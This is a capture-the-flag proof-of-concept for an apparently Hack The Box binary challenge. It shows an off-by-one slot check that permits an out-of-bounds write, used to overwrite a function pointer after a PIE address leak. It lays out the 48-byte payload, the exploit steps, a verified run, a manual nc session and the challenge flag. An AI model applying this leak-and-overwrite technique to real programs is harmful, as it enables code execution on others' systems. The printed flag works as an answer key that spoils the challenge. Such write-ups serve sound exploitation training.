# POC.md :  HTB Last Call (Working Exploit)

**Challenge:** Last Call (Easy, 4.4, 260 XP)
**Target:** `154.57.164.70:42144`
**Flag:** `HTB{th3_l3ad3rb04rd_w4s_n3v3r_th3_p01nt}`
**Script:** `/home/scop/Documents/htb-lastcall/exploit.py`

---

## Vulnerability Summary

`submit_score` uses `cmpq $0xa; jle` to validate the slot index, accepting slots 0–10 inclusive. `init_cabinet` only zeroes 10 slots (0–9). Slot 10 writes 48 bytes out-of-bounds past the cabinet array, overwriting an adjacent control structure with a flag field (offset 0) and function pointer (offset 8). `closing_time` dereferences the function pointer when the flag is non-zero.

## Exploit Payload (48 bytes, sent to slot 10)

```
Offset  Bytes        Field              Value
0x00    01 00 00 00  flag               1 (non-zero → closing_time proceeds)
0x04    00 00 00 00  padding            -
0x08    XX XX XX XX  fn_ptr             open_vault_for_real runtime addr (LE)
          XX XX XX XX                    (computed from PIE leak)
0x10    00 × 32      padding            -
```

`open_vault_for_real` opens `flag.txt` and prints its contents.

## How to Run

```bash
cd /home/scop/Documents/htb-lastcall
python3 exploit.py
```

The script:
1. Connects to `154.57.164.70:42144`
2. Views slot 0 to leak `default_jingle` pointer (offset 0x28 in the 48-byte dump)
3. Computes PIE base = `leaked - 0x8999`
4. Computes `open_vault_for_real` = `pie_base + 0x89cd`
5. Submits score to slot 10 with the 48-byte payload
6. Triggers `closing_time` → flag printed

## Verified Output

```
[+] Got menu
[+] Leaked default_jingle address: 0x00007fced8b16999
[+] PIE base: 0x00007fced8b0e000
[+] open_vault_for_real: 0x00007fced8b169cd
[+] Sending 48 bytes payload to slot 10
[+] Payload hex: 0100000000000000cd69b1d8ce7f0000000000000000000000000000000000000000000000000000000000000000
[+] Back at menu
HTB{th3_l3ad3rb04rd_w4s_n3v3r_th3_p01nt}
[+] FLAG FOUND!
```

**Note:** Each connection spawns a new process with a different PIE base. The leak and exploit must run on the same TCP connection.

## Manual Verification (nc)

```bash
$ nc 154.57.164.70 42144
1) Submit a high score
2) View a leaderboard slot
3) Closing time
4) Walk away
> 2
slot (0-9): 0
[slot 0] raw dump (48 bytes):
...
00 00 00 00 00 00 00 00 99 69 XX XX XX XX 00 00  ← leaked address bytes 40-47

> 1
slot (0-9): 10
Enter name for slot 10 (48 bytes):
[send 48 bytes: 01 00 00 00 00 00 00 00 <open_vault_for_real_LE> 00...]

> 3
.[cabinet] something ancient grinds, and the real vault finally gives way.....
HTB{th3_l3ad3rb04rd_w4s_n3v3r_th3_p01nt}
```
